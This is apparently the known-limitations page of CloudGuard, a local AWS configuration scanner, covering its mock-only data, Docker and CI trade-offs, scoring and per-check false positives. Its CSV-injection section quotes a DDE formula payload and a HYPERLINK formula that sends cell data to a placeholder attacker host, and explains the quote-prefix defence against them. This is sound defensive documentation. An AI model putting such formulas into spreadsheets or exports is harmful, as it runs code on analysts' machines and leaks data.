# Known limitations

This document is intentionally honest about what CloudGuard does **not** do.
It is updated as the project evolves.

## Current state (Phase 8, MVP)

- **Verified only against simulated data.** Every test, the CI pipeline and
  the container smoke test run on JSON fixtures that imitate boto3 responses
  (fictional account `000000000000`). There is no AWS account behind this
  project, so no check has been validated against a real AWS environment:
  real API responses may contain shapes, pagination, missing fields or
  edge cases the fixtures do not reproduce.
- **The real AWS collector does not exist yet.** Only `MockCollector` is
  implemented. `scan_mode=localstack` and `scan_mode=aws` are accepted by the
  configuration but `POST /api/scan` answers `501 Not Implemented` for them.
  A read-only (`List*`, `Get*`, `Describe*`) boto3 collector is planned.
- **Six checks.** S3 public access, security group ingress, IAM console
  MFA, permissive customer managed IAM policies, unencrypted EBS volumes and
  CloudTrail configuration. Many areas (key rotation, RDS, KMS, VPC flow
  logs, GuardDuty, ...) are not covered yet.
- **One account per scan.** `CG-CLOUDTRAIL-001` emits one account-level
  finding whose `resource_id` is the account id; multi-account scans would
  need the collector to provide one `account_id` per data set.
- **Demo regions are fixed** to `us-east-1` and `sa-east-1`;
  `CLOUDGUARD_AWS_REGION` is not used in demo mode.
- **No authentication or authorization.** The API is meant to run locally.
  Do not expose it on a public network: `POST /api/scan` is unauthenticated.
- **Findings are ephemeral.** The API is stateless by design; nothing is
  persisted between scans or across restarts. Clients keep the results.
- **Not a compliance tool.** Checks reference AWS documentation and Security
  Hub controls as technical background only. CloudGuard does not certify or
  attest compliance with any standard.
- **Finding identity** is derived from `check_id + resource_id`. Two accounts
  with a resource of the same name would produce the same `finding_id`;
  multi-account support would need the account id in the hash.

## Docker packaging

- **Base image pinned by tag, not by digest.** `python:3.14.10-slim-trixie`
  can be re-pointed by its publisher; a digest pin would make builds
  byte-for-byte reproducible; now that Dependabot watches the base image it
  could bump digests too, but that is not done yet (see the comment in
  `docker/Dockerfile`).
- **Debian security updates are applied at build time** (`apt-get upgrade`
  in the runtime stage). Two builds of the same commit can therefore contain
  different Debian package versions, and the upgraded packages add about
  17 MiB (256 MB instead of 238 MB), because the old copies remain in the
  base image's lower layer.
- **The lock has exact versions but no hashes.** `pip install --require-hashes`
  would also detect a tampered package on the index; generating hashes needs
  a lock tool that is not a project dependency yet.
- **`requirements.lock` is maintained by hand** (`pip freeze` in a fresh Linux
  environment) and can drift from `requirements.txt`; a test checks that every
  direct dependency is pinned in it.
- **The base image still ships OS tools** (`sh`, `apt`, coreutils). A distroless
  or scratch-style image would remove them at the cost of debuggability and a
  healthcheck without a shell. The base image's pip is uninstalled, but its
  bytes remain in the lower base layer (only hidden by the later layer).
- **Port 8000 is published on 127.0.0.1 only.** Reaching the container from
  another machine requires changing `docker-compose.yml` and, before that,
  adding authentication.
- **`uvicorn[standard]` brings `watchfiles`**, used only by `--reload`; it is
  installed in the image but never imported at runtime.
- **CPU/memory limits are conservative** (0.5 CPU, 256 MiB) for a demo
  workload; real accounts with many resources may need more.

## Continuous integration

- **The smoke test is a smoke test.** It proves the image builds, starts
  healthy with its hardening and answers the main routes; it does not
  exercise every endpoint or the dashboard's JavaScript in a browser.
- **The image scan gates only fixable HIGH/CRITICAL vulnerabilities.**
  Vulnerabilities without an upstream fix, and LOW/MEDIUM ones, are reported
  but never fail the build (see the comment in `ci.yml`). Trivy downloads its
  vulnerability database on every run; an outage of that download fails the
  job without any problem in the image.
- **Dependabot does not regenerate `backend/requirements.lock`.** It updates
  the ranges in `requirements.txt` / `requirements-dev.txt`; the exact
  versions installed in the image still have to be refreshed by hand
  (`pip freeze` in a fresh Linux environment), so a lock update is a
  separate, reviewed commit.
- **Same-tag base image rebuilds are not detected.** Dependabot proposes a
  new tag (e.g. a newer Python patch release), but Debian security fixes are
  often published by rebuilding the *same* tag. They reach the image on the
  next build, and the Trivy gate reports them when they are missing.
- **Single platform.** CI tests on Linux (`ubuntu-24.04`, `linux/amd64`
  image); development also happens on Windows, which CI does not cover.
- **The pip-audit result depends on the day.** A new advisory can turn a
  green commit red without any code change; that is intended (the pipeline
  then reports a real, newly known risk).
- **No branch protection is configured from the repository.** Requiring the
  CI checks before merging is a GitHub setting, not part of the code.

## Web dashboard

- **Results are lost on reload.** The page keeps the last scan in memory only,
  by design (stateless API, no browser storage).
- **No column sorting or text search** in the findings table yet; it is sorted
  by severity and filtered by severity, service and status.
- **`/docs` is not offline.** FastAPI's interactive docs load Swagger UI from
  a CDN; the dashboard itself makes no external request.
- **Single scan at a time**, no comparison between scans.
- Browser support targets current evergreen browsers (native ES modules,
  `CSS.escape`, Clipboard API with a manual-copy fallback).

## Report export (CSV / JSON)

### CSV injection: decision and residual risk

Resource names, security group names and rule descriptions come from the
audited environment, so whoever controls that environment controls part of
the report. A cell starting with `=`, `+`, `-` or `@` (or TAB/CR) is run as a
formula by Excel, LibreOffice and Google Sheets; payloads such as
`=cmd|'/c calc'!A1` (DDE) or `=HYPERLINK("https://attacker/?"&A1, ...)`
(data exfiltration on click) would execute on the analyst's machine.

**Decision:** the CSV exporter prefixes any such value with a single quote
(`'`), the technique recommended by OWASP. It also covers values whose first
non-blank character is an operator (some importers trim spaces), a leading
line feed, and the full-width operators U+FF1D/U+FF0B/U+FF0D/U+FF20. It is
applied to **every** column, so a future check cannot forget it. Every field
is quoted and written by the standard `csv` module. Tests use real payloads.

Consequences and residual risk:

- **The CSV alters data on purpose.** A value such as `-1` becomes `'-1`.
  The CSV is for people reading a spreadsheet; the **JSON export keeps the
  exact, unaltered values** for tools and evidence.
- **Locale separators.** The protection assumes the file is split on commas.
  Excel in locales whose list separator is `;` (e.g. pt-BR) opens a comma CSV
  by double-click as a single column, and a cell boundary could then fall
  after an embedded `;`, where no prefix was added. To open the report in
  such a locale, use *Data > From Text/CSV* (comma delimiter, UTF-8), or
  LibreOffice, which shows an import dialog. A `sep=,` first line was
  rejected: it is known to make Excel ignore the BOM, which breaks accented
  text.
- The neutralization targets spreadsheet formula evaluation only. Any other
  consumer must treat the report as untrusted input.

### Other export limitations

- **Filtered JSON keeps the scan summary.** When only filtered findings are
  exported, `summary` (counts and score) still describes the whole scan, the
  same numbers the dashboard shows; it is not recomputed for the subset.
- **Export order** follows the Findings table (most severe first), not the
  order returned by `POST /api/scan`.
- **No request size limit** on `POST /api/reports/*` beyond the server's
  defaults. Acceptable for a local, single-user tool; a deployed version
  would need a body size limit and authentication.
- The file name timestamp is the export time (UTC), not the scan time; the
  scan time is inside the file.
- No PDF or HTML report yet.

## Security score

`summary.score` (0-100) is computed as
`100 * (1 - failed_weight / evaluated_weight)`, see `app/core/scoring.py`.

- **Relative, not absolute.** The score only reflects the resources and
  checks that were evaluated. It is useful to follow one environment over
  time, but it is **not comparable between environments of different sizes**
  or with different sets of checks: one critical issue among 5 resources and
  among 500 resources weigh very differently.
- **No data is not a good score.** When nothing was evaluated the score is
  `null`, never 100.
- Weights per severity (`CRITICAL=10, HIGH=7, MEDIUM=4, LOW=1, INFO=0`) are a
  design choice, not an industry standard.

## False positives per check

Each check documents its known false-positive scenarios in
`CheckMetadata.false_positive_note` (also returned in every finding). Details
in [CHECKS.md](CHECKS.md).

| Check ID | Known false-positive scenarios |
|----------|-------------------------------|
| CG-S3-001 | Buckets public by design (static website, open dataset). Policy `Condition` blocks (`aws:SourceIp`, `aws:PrincipalOrgID`, `aws:SourceVpce`) are not interpreted. Account-level Block Public Access is ignored, and public grants already neutralized by `IgnorePublicAcls`/`RestrictPublicBuckets` are still reported. |
| CG-EC2-001 | Ports 80/443 open on a public web front end are expected (reported as LOW). Security groups not attached to any resource are reported the same way. Compensating controls (NACL, WAF, load balancer in front) are not evaluated. |
| CG-IAM-001 | Break-glass accounts with out-of-band hardware MFA. Environments using IAM Identity Center or federation, where MFA is enforced by the identity provider. Admin rights inherited from groups or inline policies are not detected (possible under-rating). |
| CG-IAM-002 | AWS managed policies (e.g. `AdministratorAccess`) are deliberately not evaluated: they are legitimate as policies, the risk is who they are attached to (another check). `Condition` blocks are not interpreted, so a wildcard limited by IP, MFA or organization is still reported. Unattached policies are reported as latent risk. Inline policies, boundaries, SCPs, partial wildcards (`s3:Get*`) and wildcard role ARNs are not evaluated (possible false negatives). |
| CG-EC2-002 | Encryption at rest does not protect against access through the instance's operating system nor against compromised credentials allowed to use the volume or KMS key. Volumes created before encryption by default may be in a planned migration. The KMS key type is not evaluated. |
| CG-CLOUDTRAIL-001 | Accounts audited centrally by an AWS Organizations trail in a log archive account do not need a local trail. A single stopped trail produces two findings (trail CRITICAL, account HIGH) for one root cause. Bucket policy, encryption, CloudWatch Logs, data events and actual delivery are not checked. |
